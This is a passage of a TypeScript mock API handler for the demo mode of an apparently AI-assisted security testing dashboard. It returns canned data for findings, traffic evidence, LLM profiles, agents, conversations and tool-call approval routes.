    // Message body pagination: GET /traffic/{binding_id}/body — demo bodies are not truncated; return an empty continuation page.
    if (seg.length === 6 && seg[5] === "body" && m === "GET") {
      const binding = bindings.find((item) => item.id === seg[4]);
      if (!binding) throw new Error("evidence not found");
      const body = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      const side = q.get("side") === "request" ? body.req : body.resp;
      return mockEvidencePreview(side);
    }
    // Bind traffic: POST /traffic
    if (seg.length === 4 && m === "POST") {
      const refs = Array.isArray(b.traffic_refs) ? (b.traffic_refs as MockBindingSeed[]) : [];
      for (const ref of refs) {
        if (!ref.traffic_id || bindings.some((item) => item.snapshot.source_traffic_id === ref.traffic_id)) continue;
        bindings.push({
          id: String(++mockBindingSeq),
          finding_id: findingID,
          snapshot_id: `snap-${ref.traffic_id}`,
          role: ref.role ?? "supporting",
          note: ref.note ?? "",
          position: bindings.length,
          created_at: new Date().toISOString(),
          snapshot: mockBuildSnapshot(ref.traffic_id),
        });
      }
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // Reorder: PUT /traffic/order
    if (seg.length === 5 && seg[4] === "order" && m === "PUT") {
      const order = Array.isArray(b.binding_ids) ? (b.binding_ids as string[]) : [];
      bindings.sort((left, right) => order.indexOf(left.id) - order.indexOf(right.id));
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // Edit note / unbind: PATCH|DELETE /traffic/{binding_id}
    if (seg.length === 5 && (m === "PATCH" || m === "DELETE")) {
      const index = bindings.findIndex((item) => item.id === seg[4]);
      if (index < 0) throw new Error("evidence not found");
      if (m === "DELETE") {
        bindings.splice(index, 1);
      } else {
        if (typeof b.role === "string") bindings[index].role = b.role as TrafficEvidenceRole;
        if (typeof b.note === "string") bindings[index].note = b.note;
      }
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // List: GET /traffic
    return mockTrafficSummary(findingID);
  }
  // Single finding: GET detail / PATCH status/severity/name/class (the demo mutates the in-memory object directly).
  if (seg[0] === "exploration" && seg[1] === "findings" && seg.length === 3 && seg[2] !== "stats") {
    const f = mockFindings.find((x) => x.id === seg[2]);
    if (!f) return {};
    if (m === "PATCH") {
      if (typeof b.status === "string") f.status = b.status as typeof f.status;
      if (typeof b.report_state === "string") f.report_state = b.report_state as typeof f.report_state;
      if (typeof b.severity === "string") f.severity = b.severity as typeof f.severity;
      if (typeof b.name === "string") f.name = b.name;
      if (typeof b.vulnclass === "string") f.vulnclass = b.vulnclass;
    }
    const contextTaskId = q.get("context_task");
    const contextTask = contextTaskId ? mockTasks.find((item) => item.id === contextTaskId) : undefined;
    const inherited = !!(
      contextTask &&
      f.task_id &&
      f.task_id !== contextTask.id &&
      contextTask.source_task_ids?.includes(f.task_id)
    );
    return {
      ...f,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
      ...(inherited ? { inherited: true, source_task_id: f.task_id } : {}),
    };
  }
  if (path === "/exploration/findings") {
    // finding_id=id: the real backend uses the separate table row id as the status/detail handle; the mock uses its own id instead.
    // report is only returned by the detail endpoint and stripped from lists (consistent with the backend).
    const withFid = (f: (typeof mockFindings)[number]) => ({
      ...f,
      report: undefined,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
    });
    if (task) {
      const owner = mockTasks.find((item) => item.id === task);
      const sources = new Set(owner?.source_task_ids ?? []);
      return mockFindings
        .filter((f) => f.task_id === task || (!!f.task_id && sources.has(f.task_id)))
        .map((f) => ({
          ...withFid(f),
          ...(f.task_id !== task ? { inherited: true, source_task_id: f.task_id } : {}),
        }));
    }
    // Global: with page/limit → a pagination object; otherwise a bare array (dashboard).
    if (!q.has("page") && !q.has("limit")) return mockFindings.map(withFid);
    const sev = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope"));
    list.sort((a, b) =>
      q.get("sort") === "severity"
        ? sev[b.severity] - sev[a.severity] || +new Date(b.ts) - +new Date(a.ts)
        : +new Date(b.ts) - +new Date(a.ts),
    );
    const rawPage = Number(q.get("page") ?? 1);
    const rawPageSize = Number(q.get("limit") ?? 20);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(200, Math.floor(rawPageSize)) : 20;
    return {
      items: list.slice((page - 1) * pageSize, page * pageSize).map(withFid),
      total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/intents") {
    if (q.has("page")) {
      const before = Number(q.get("before") ?? 0);
      const limit = Math.max(1, Number(q.get("limit") ?? 300));
      let list = mockIntents;
      if (before > 0) list = list.filter((intent) => Number(intent.id.replace(/\D/g, "") || intent.id) < before);
      return { items: list.slice(0, limit), has_more: list.length > limit };
    }
    return mockIntents;
  }
  if (path === "/exploration/tokens") {
    const selectedTask = task ? mockTasks.find((item) => item.id === task) : undefined;
    return {
      workers: D.tokenWorkers,
      sessions: D.tokenSessions,
      total: selectedTask?.tokens ?? D.tokenTotal,
    };
  }
  if (path === "/exploration/graph") return D.explorationGraph;
  // Broadcast board: same semantics as the backend /exploration/nodes — paginated by creation order (ts + id in the mock),
  // also returning the edges involved on this page plus the nodes at the other ends.
  if (path === "/exploration/nodes") {
    const all = D.explorationGraph.nodes;
    const kinds = new Set((q.get("kind") ?? "").split(",").filter(Boolean));
    const states = new Set((q.get("state") ?? "").split(",").filter(Boolean));
    const needle = (q.get("q") ?? "").trim().toLowerCase();
    const asc = q.get("order") === "asc";
    const page = Math.max(1, Number(q.get("page") ?? 1));
    const size = Math.min(200, Math.max(1, Number(q.get("size") ?? 20)));
    const rank = (id: string) => all.findIndex((n) => n.id === id);
    const matched = all
      .filter((n) => (kinds.size === 0 || kinds.has(n.type)) && (states.size === 0 || states.has(n.state)))
      .filter(
        (n) =>
          !needle ||
          // Matching content / source / node id is enough (the id accepts the "#41" form).
          `${n.payload ?? ""} ${n.origin} ${n.id}`.toLowerCase().includes(needle.replace(/^#/, "")),
      )
      .sort((a, b) => {
        const d = Date.parse(a.ts) - Date.parse(b.ts) || rank(a.id) - rank(b.id);
        return asc ? d : -d;
      });
    const items = matched.slice((page - 1) * size, page * size);
    const onPage = new Set(items.map((n) => n.id));
    const edges = D.explorationGraph.edges.filter((e) => onPage.has(e.src) || onPage.has(e.dst));
    const refs: Record<string, (typeof all)[number]> = {};
    for (const e of edges) {
      for (const id of [e.src, e.dst]) {
        if (onPage.has(id) || refs[id]) continue;
        const node = all.find((n) => n.id === id);
        if (node) refs[id] = node;
      }
    }
    // Also return the assets anchored by this page's nodes (including neighbors) for the expansion view.
    const assets: Record<string, ReturnType<typeof D.nodeAssetsFor>> = {};
    for (const id of new Set([...onPage, ...Object.keys(refs)])) {
      const anchored = D.nodeAssetsFor(id);
      if (anchored.length > 0) assets[id] = anchored;
    }
    return { items, total: matched.length, page, size, edges, refs, assets };
  }
  if (path === "/exploration/activity" && seg.length === 2) {
    const since = Number(q.get("since") ?? 0);
    const limit = Math.max(1, Number(q.get("limit") ?? 300));
    const items = mockActivity.filter((item) => item.seq > since).slice(0, limit);
    return { items, cursor: items.length ? items[items.length - 1].seq : since };
  }
  if (seg[0] === "exploration" && seg[1] === "activity" && seg.length === 3) {
    const a = mockActivity.find((x) => x.seq === Number(seg[2]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (path === "/tokens/daily") return D.dailyTokens;
  if (path === "/tokens/conversations") return D.convTokens;

  // ── traffic / audit / settings ──
  if (path === "/audit") return D.audit;
  if (path === "/traffic" && m === "DELETE") return { deleted: 0 };
  if (path === "/traffic/hosts" && m === "DELETE") return { deleted: (b.hosts as unknown[])?.length ?? 0 };
  if (path === "/traffic/hosts") return { hosts: D.trafficHosts };
  if (path === "/traffic") return D.traffic;
  if (path === "/traffic/exchange") return D.trafficStreamDetails[q.get("id") ?? ""] ?? D.trafficDetail;
  if (path === "/traffic/stream") {
    const direction = (q.get("direction") ?? "").trim().toLowerCase();
    if (direction && direction !== "c2s" && direction !== "s2c") throw new Error("invalid stream direction");
    const items = (D.trafficStreamMessages[q.get("exchange") ?? ""] ?? []).filter(
      (message) => !direction || message.direction === direction || message.direction === "meta",
    );
    const offset = Math.max(0, Number(q.get("offset")) || 0);
    const requestedLimit = Number(q.get("limit"));
    const limit = requestedLimit > 0 ? Math.min(200, requestedLimit) : 50;
    return {
      items: items.slice(offset, offset + limit),
      total: items.length,
      message_total: items.filter((message) => message.direction !== "meta").length,
    };
  }
  if (path === "/settings" && m === "GET") return D.settings;
  if (path === "/settings" && m === "PUT") return { ...D.settings, ...b };
  if (path === "/settings/web-search/test") return { ok: true, count: 5, backend: D.settings.web_search_backend };
  if (path === "/settings/python/detect") return { python_interpreter: "/usr/bin/python3" };
  if (path === "/chat")
    return {
      reply:
        "(demo) I have injected this suggestion as a high-priority intent; the work agent will execute it as soon as possible.",
      mode: "hint",
    };
  if (path === "/gc") return { removed: 0 };

  // ── Tool execution history ──
  if (path === "/commands" && m === "GET") return { commands: D.commandRecords, total: D.commandRecords.length };
  if (path === "/commands/stats" && m === "GET") {
    const tally = new Map<string, { tool: string; total: number; errors: number }>();
    for (const c of D.commandRecords) {
      const tool = c.tool || "-";
      const s = tally.get(tool) ?? { tool, total: 0, errors: 0 };
      s.total++;
      if (c.is_error) s.errors++;
      tally.set(tool, s);
    }
    return { stats: [...tally.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  // ── LLM ──
  if (path === "/llm/records" && m === "GET") return { records: mockLLMRecords, total: mockLLMRecords.length };
  if (path === "/llm/records" && m === "DELETE") return { deleted: 0 };
  if (path === "/llm/records/tasks") {
    const counts = new Map<string, number>();
    for (const record of mockLLMRecords) {
      if (record.task_id) counts.set(record.task_id, (counts.get(record.task_id) ?? 0) + 1);
    }
    return { tasks: [...counts].map(([task_id, count]) => ({ task_id, count })) };
  }
  if (seg[0] === "llm" && seg[1] === "records" && seg.length === 3 && m === "GET") {
    return D.llmRecordDetail(Number(seg[2]), mockLLMRecords);
  }
  if (path === "/llm" && m === "GET") return D.llmConfig;
  if (path === "/llm" && m === "POST") return { ok: true };
  if (path === "/llm/test") {
    const agent = b.mode === "agent";
    return {
      ok: true,
      latency_ms: agent ? 286 : 128,
      model: String(b.model ?? "claude-opus-4-8"),
      reply: agent ? "PROBE_OK" : "OK",
      tool_calls: agent ? 1 : undefined,
    };
  }
  if (path === "/llm/profiles" && m === "GET") return { profiles: D.llmProfiles };
  if (path === "/llm/profiles" && m === "POST") return { id: Number(b.id) || 3 };
  if (path === "/llm/profiles/active") return { ok: true };
  if (path === "/llm/checks" && m === "GET") return { checks: D.llmChecks };
  if (path === "/llm/checks" && m === "POST") {
    const ids = Array.isArray(b.ids) ? b.ids.map(Number) : [];
    const mode = String(b.mode ?? "both");
    const selected = ids.length ? D.llmChecks.filter((check) => ids.includes(Number(check.profile_id))) : D.llmChecks;
    return {
      checks: selected.map((check) =>
        mode === "agent"
          ? {
              ...check,
              agent: {
                status: "ok",
                checked_at: new Date().toISOString(),
                latency_ms: 286,
                tool_calls: 1,
              },
            }
          : check,
      ),
    };
  }
  if (path === "/llm/pool" && m === "GET") return D.llmPool;
  if (path === "/llm/pool/reset")
    return { ...D.llmPool, chain: D.llmPool.chain.map((c) => ({ ...c, state: "ok", fails: 0, cooldown_secs: 0 })) };
  if (seg[0] === "llm" && seg[1] === "profiles" && seg.length === 3 && m === "DELETE")
    return { deleted: Number(seg[2]) };

  // ── agents ──
  if (path === "/agents" && m === "GET") return { agents: D.agents };
  if (path === "/agents" && m === "POST")
    return {
      id: "9",
      key: String(b.key ?? "custom"),
      name: String(b.name ?? ""),
      role: "custom",
      builtin: false,
      enabled: true,
    };
  if (seg[0] === "agents" && seg.length === 2 && m === "GET") return D.agentDetail(seg[1]);
  if (seg[0] === "agents" && seg[2] === "triggers" && m === "GET") return { triggers: [] };
  if (seg[0] === "agents" && seg[2] === "prompts") return { versions: D.agentDetail(seg[1]).versions };
  if (seg[0] === "agents" && seg[2] === "variables") return { variables: D.agentDetail(seg[1]).variables };
  if (seg[0] === "agents" && seg[2] === "prompt" && seg[3] === "preview")
    return { rendered: String(b.template ?? "").replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
  if (seg[0] === "agents" && seg[2] === "visibility" && m === "GET") return D.agentDetail(seg[1]).visibility;

  // ── conversations ──
  if (path === "/conversations" && m === "GET") {
    sortMockConversations();
    return {
      conversations: structuredClone(
        mockConversations.map((conversation) => ({
          ...conversation,
          running: mockRetests.some(
            (item) => item.conversation_id === conversation.id && ["pending", "running"].includes(item.status),
          ),
        })),
      ),
    };
  }
  if (path === "/conversations" && m === "POST") {
    const now = new Date().toISOString();
    const title = String(b.title ?? "").trim() || "New conversation";
    const conversation: Conversation = {
      id: mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1,
      agent_key: String(b.agent_key ?? "mainagent"),
      title,
      llm_profile_id: typeof b.llm_profile_id === "number" ? b.llm_profile_id : undefined,
      pinned: false,
      created_at: now,
      updated_at: now,
    };
    mockConversations.unshift(conversation);
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "PATCH") {
    const conversation = mockConversations.find((item) => item.id === Number(seg[1]));
    if (!conversation) return {};
    if (typeof b.title === "string") conversation.title = b.title.trim();
    if (typeof b.pinned === "boolean") {
      conversation.pinned = b.pinned;
      conversation.pinned_at = b.pinned ? (conversation.pinned_at ?? new Date().toISOString()) : null;
    }
    conversation.updated_at = new Date().toISOString();
    sortMockConversations();
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    stopMockRetest(id);
    const index = mockConversations.findIndex((item) => item.id === id);
    if (index >= 0) mockConversations.splice(index, 1);
    for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
    return { deleted: id };
  }
  if (path === "/conversations/delete/batch" && m === "POST") {
    const ids = Array.isArray(b.ids)
      ? [...new Set(b.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))]
      : [];
    const items = ids.map((id) => {
      const index = mockConversations.findIndex((item) => item.id === id);
      if (index < 0) return { id, ok: false, error: "conversation not found" };
      mockConversations.splice(index, 1);
      stopMockRetest(id);
      for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
      return { id, ok: true };
    });
    return { items };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 3 && m === "GET") {
    const items = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const running = mockRetests.some(
      (item) => item.conversation_id === Number(seg[1]) && ["pending", "running"].includes(item.status),
    );
    return { items, cursor: items.length ? items[items.length - 1].seq : 0, running };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 4) {
    const msgs = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const a = msgs.find((x) => x.seq === Number(seg[3]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && m === "POST") return { status: "ok" };
  if (seg[0] === "conversations" && seg[2] === "stop") {
    stopMockRetest(Number(seg[1]));
    return { status: "stopped" };
  }

  // ── tools ──
  if (path === "/tools" && m === "GET") return { tools: D.tools };
  if (path === "/tools/custom" && m === "POST") return { key: String(b.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "(demo) Sample tool execution output.", is_error: false };

  // ── mcp ──
  if (path === "/mcp" && m === "GET") return { servers: D.mcpServers };
  if (path === "/mcp" && m === "POST") return { id: 3 };
  if (seg[0] === "mcp" && seg[2] === "tools") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg[2] === "refresh") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg.length === 2 && m === "DELETE") return { deleted: Number(seg[1]) };

  // ── scopesentry (demo: not configured) ──
  if (path === "/sync/scopesentry/status")
    return { exists: false, configured: false, enabled: false, reachable: false, tools: [] };
  if (path === "/sync/scopesentry/projects") return { projects: [], tag: {} };
  if (path === "/sync/scopesentry/tasks") return { tasks: [] };
  if (path === "/sync/scopesentry/sync") return { synced: {}, companies: null, warnings: null, errors: null };

  // ── skills ──
  if (path === "/skills" && m === "GET") return { skills: D.skills };
  if (path === "/skills/missing") return { missing: D.missingSkills };
  if (seg[0] === "skills" && seg[2] === "usage") return { calls: D.skillCalls };
  if (path === "/skills" && m === "POST") return { name: String(b.name ?? "new-skill") };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length === 3) return { files: ["SKILL.md"] };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length >= 4)
    return {
      content: "# SKILL.md\n\n(demo) This is a sample description file for this skill.",
      file: seg.slice(3).join("/"),
    };

  // ── visibility ──
  if (seg[0] === "visibility" && m === "GET") return { agents: [] };

  // ── intercept ──
  if (path === "/intercept/rules" && m === "GET") return { rules: D.interceptRules };
  if (seg[0] === "intercept" && seg[1] === "rules" && seg[3] === "toggle")
    return { ok: true, enabled: b.enabled ?? true };
  if (path === "/intercept/pending" && m === "GET")
    return { pending: mockInterceptHistory.filter((r) => r.status === "pending") };
  if (seg[0] === "intercept" && seg[1] === "pending" && seg[3] === "decide") {
    const id = Number(seg[2]);
    const row = mockInterceptHistory.find((r) => r.id === id) ?? mockInterceptPending.find((r) => r.id === id);
    if (row?.status !== "pending") throw new Error("approval already processed or not found; refresh the records");
    if (b.decision !== "allowed" && b.decision !== "denied") throw new Error("invalid approval action");
    row.status = b.decision;
    row.decided_at = new Date().toISOString();
    const detail = mockInterceptDetails[id];
    if (detail) {
      detail.effective_action = b.decision === "allowed" ? "allow" : "deny";
      detail.decision_reason = b.decision === "allowed" ? "Manually allowed" : "Manually denied";
      detail.execution_status = b.decision === "allowed" ? "unknown" : "not_executed";
      detail.output = b.decision === "allowed" ? "Demo mode did not execute the tool." : "";
    }
    return { ok: true };
  }
  if (seg[0] === "intercept" && seg[1] === "history" && seg.length === 3) {
    const row = mockInterceptHistory.find((r) => r.id === Number(seg[2]));
    if (!row) throw new Error("approval record not found");
    return { ...row, audit: mockInterceptDetails[row.id] ?? null };
  }
  if (seg[0] === "intercept" && seg[1] === "pending" && seg.length === 3 && m === "GET")
    return mockInterceptPending.find((p) => p.id === Number(seg[2])) ?? null;
  if (path === "/intercept/history" || (seg[0] === "intercept" && seg[1] === "task")) {
    const status = q.get("status") || "";
    const decisionSource = q.get("decision_source") || "";
    if (status && !["pending", "allowed", "denied", "timeout"].includes(status))
      throw new Error("invalid approval status");
    if (decisionSource && !["model", "rule", "unknown"].includes(decisionSource))
      throw new Error("invalid decision source");
    const decidedBy = q.get("decided_by") || "";
    if (decidedBy && !["human", "rule", "model", "system"].includes(decidedBy)) throw new Error("invalid decided_by");
    const filtered = mockInterceptHistory.filter((row) => {
      const source =
        row.decision_source || (row.rule_id ? "rule" : row.reason?.startsWith("[model]") ? "model" : "unknown");
      return (
        (seg[1] !== "task" || row.task_id === decodeURIComponent(seg[2])) &&
        (!status || row.status === status) &&
        (!decisionSource || source === decisionSource) &&
        (!decidedBy || row.decided_by === decidedBy)
      );
    });
    if (!q.has("page") && !q.has("size") && !status && !decisionSource && !decidedBy)
      return { items: filtered, total: filtered.length };
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size),
      total: filtered.length,
      page,
      page_size: size,
    };
  }
  if (path === "/intercept/tool-config") return { enabled_tools: ["bash"] };
  if (path === "/intercept/judge" && m === "GET")
    return {
      enabled: false,
      profile_id: 0,
      prompt: "",
      timeout_seconds: 15,
      fail_action: "allow",
      ask_timeout_seconds: 300,
      ask_timeout_action: "deny",
    };
  if (path === "/intercept/judge" && m === "PUT") return { ok: true };
  if (path === "/intercept/judge/usage" && m === "GET")
    return {
      calls: 0,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
      daily: [],
    };

  // ── Side questions (/btw): no side-question sessions in the demo ──
  // Must match explicitly: a path ending in s is treated as a collection by the read fallback below and returns [], leaving items undefined.
  if (seg.at(-1) === "side-questions") {
    if (m === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (m === "POST") throw new Error("demo mode does not support side questions");
  }

  // ── Write fallback: succeed without persisting ──
  if (["POST", "PUT", "PATCH", "DELETE"].includes(m)) return { ok: true };

  // ── Read fallback: [] for collections, {} for the rest ──
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(
    path,
  )
    ? []
    : {};
}
